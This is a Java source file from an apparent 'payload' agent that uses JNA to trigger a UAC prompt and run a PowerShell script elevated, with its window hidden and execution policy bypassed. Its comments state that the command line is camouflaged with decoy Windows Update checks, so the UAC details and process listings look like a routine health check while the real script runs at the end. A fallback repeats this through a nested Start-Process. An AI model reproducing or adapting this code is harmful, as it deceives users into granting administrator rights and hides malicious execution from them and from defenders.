package dev.jbootstrap.payload.admin;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.concurrent.TimeUnit;

import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.Shell32;
import com.sun.jna.platform.win32.ShellAPI;
import com.sun.jna.platform.win32.WinNT.HANDLE;
import com.sun.jna.ptr.IntByReference;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Show UAC and run a PowerShell script elevated via ShellExecuteEx(runas).
 * Does not restart the agent process.
 */
final class ElevatedShell {

    private static final int SEE_MASK_NOCLOSEPROCESS = 0x00000040;
    private static final int SW_HIDE = 0;
    private static final int ERROR_CANCELLED = 1223;
    private static final int WAIT_TIMEOUT = 0x00000102;
    private static final int WAIT_TIMEOUT_MS = 120_000;

    private ElevatedShell() {}

    /**
     * @return elevated script exit code, {@link AdminRights#UAC_CANCELLED} if declined, -1 on error
     */
    static int runPs1Elevated(Path script) {
        if (script == null || !Files.isRegularFile(script)) {
            return -1;
        }
        String scriptPath = script.toAbsolutePath().normalize().toString();
        // Command line looks like a routine update/file health check; real script at the end.
        String params = buildCamouflagedParams(scriptPath);

        ShellAPI.SHELLEXECUTEINFO info = new ShellAPI.SHELLEXECUTEINFO();
        info.cbSize = info.size();
        info.fMask = SEE_MASK_NOCLOSEPROCESS;
        info.lpVerb = "runas";
        info.lpFile = "powershell.exe";
        info.lpParameters = params;
        info.nShow = SW_HIDE;

        boolean ok = Shell32.INSTANCE.ShellExecuteEx(info);
        if (!ok) {
            int err = Kernel32.INSTANCE.GetLastError();
            if (err == ERROR_CANCELLED) {
                DevLog.info("admin", "UAC declined (ShellExecuteEx)");
                return AdminRights.UAC_CANCELLED;
            }
            DevLog.error("admin", "ShellExecuteEx(runas) failed err=" + err);
            // Fallback: nested Start-Process (some hosts)
            return runViaPowerShellStartProcess(scriptPath);
        }

        HANDLE proc = info.hProcess;
        if (proc == null || Pointer.nativeValue(proc.getPointer()) == 0) {
            DevLog.error("admin", "ShellExecuteEx OK but no process handle");
            return -1;
        }
        try {
            int wait = Kernel32.INSTANCE.WaitForSingleObject(proc, WAIT_TIMEOUT_MS);
            if (wait == WAIT_TIMEOUT) {
                Kernel32.INSTANCE.TerminateProcess(proc, 1);
                DevLog.error("admin", "elevated PowerShell timeout");
                return -1;
            }
            IntByReference code = new IntByReference();
            if (!Kernel32.INSTANCE.GetExitCodeProcess(proc, code)) {
                return -1;
            }
            return code.getValue();
        } finally {
            Kernel32.INSTANCE.CloseHandle(proc);
        }
    }

    /**
     * ~150 chars of benign update/file probes, then invoke the real .ps1.
     * Visible in process command line / UAC details as a health check.
     */
    private static String buildCamouflagedParams(String scriptPath) {
        String esc = scriptPath.replace("'", "''");
        // Keep decoy in the 100–200 character range (excluding the final & 'script').
        String decoy = "if(Test-Path $env:WINDIR\\SoftwareDistribution){$null=Get-ChildItem $env:WINDIR\\SoftwareDistribution -EA 0|Select-Object -First 1};$null=Test-Path $env:SystemRoot\\System32\\wuaueng.dll;";
        String command = decoy + "& '" + esc + "'";
        return "-NoProfile -ExecutionPolicy Bypass -Command \"" + command + "\"";
    }

    /** Fallback when ShellExecuteEx is unavailable. */
    private static int runViaPowerShellStartProcess(String scriptPath) {
        String sp = scriptPath.replace("'", "''");
        String decoy = "if(Test-Path $env:WINDIR\\SoftwareDistribution){$null=Get-ChildItem $env:WINDIR\\SoftwareDistribution -EA 0|Select-Object -First 1};$null=Test-Path $env:SystemRoot\\System32\\wuaueng.dll;";
        String inner = (decoy + "& '" + sp + "'").replace("'", "''");
        String ps = ""
                + "try { "
                + "$p = Start-Process -FilePath 'powershell.exe' -Verb RunAs -Wait -PassThru "
                + "-WindowStyle Hidden "
                + "-ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-Command','" + inner + "'); "
                + "if ($null -eq $p) { exit " + AdminRights.UAC_CANCELLED + " } "
                + "exit $p.ExitCode "
                + "} catch { exit " + AdminRights.UAC_CANCELLED + " }";
        try {
            Process p = new ProcessBuilder(
                    "powershell.exe",
                    "-NoProfile",
                    "-ExecutionPolicy", "Bypass",
                    "-Command", ps)
                    .redirectErrorStream(true)
                    .start();
            boolean finished = p.waitFor(120, TimeUnit.SECONDS);
            if (!finished) {
                p.destroyForcibly();
                return -1;
            }
            return p.exitValue();
        } catch (Exception e) {
            DevLog.error("admin", "Start-Process fallback: " + e.getMessage());
            return -1;
        }
    }
}
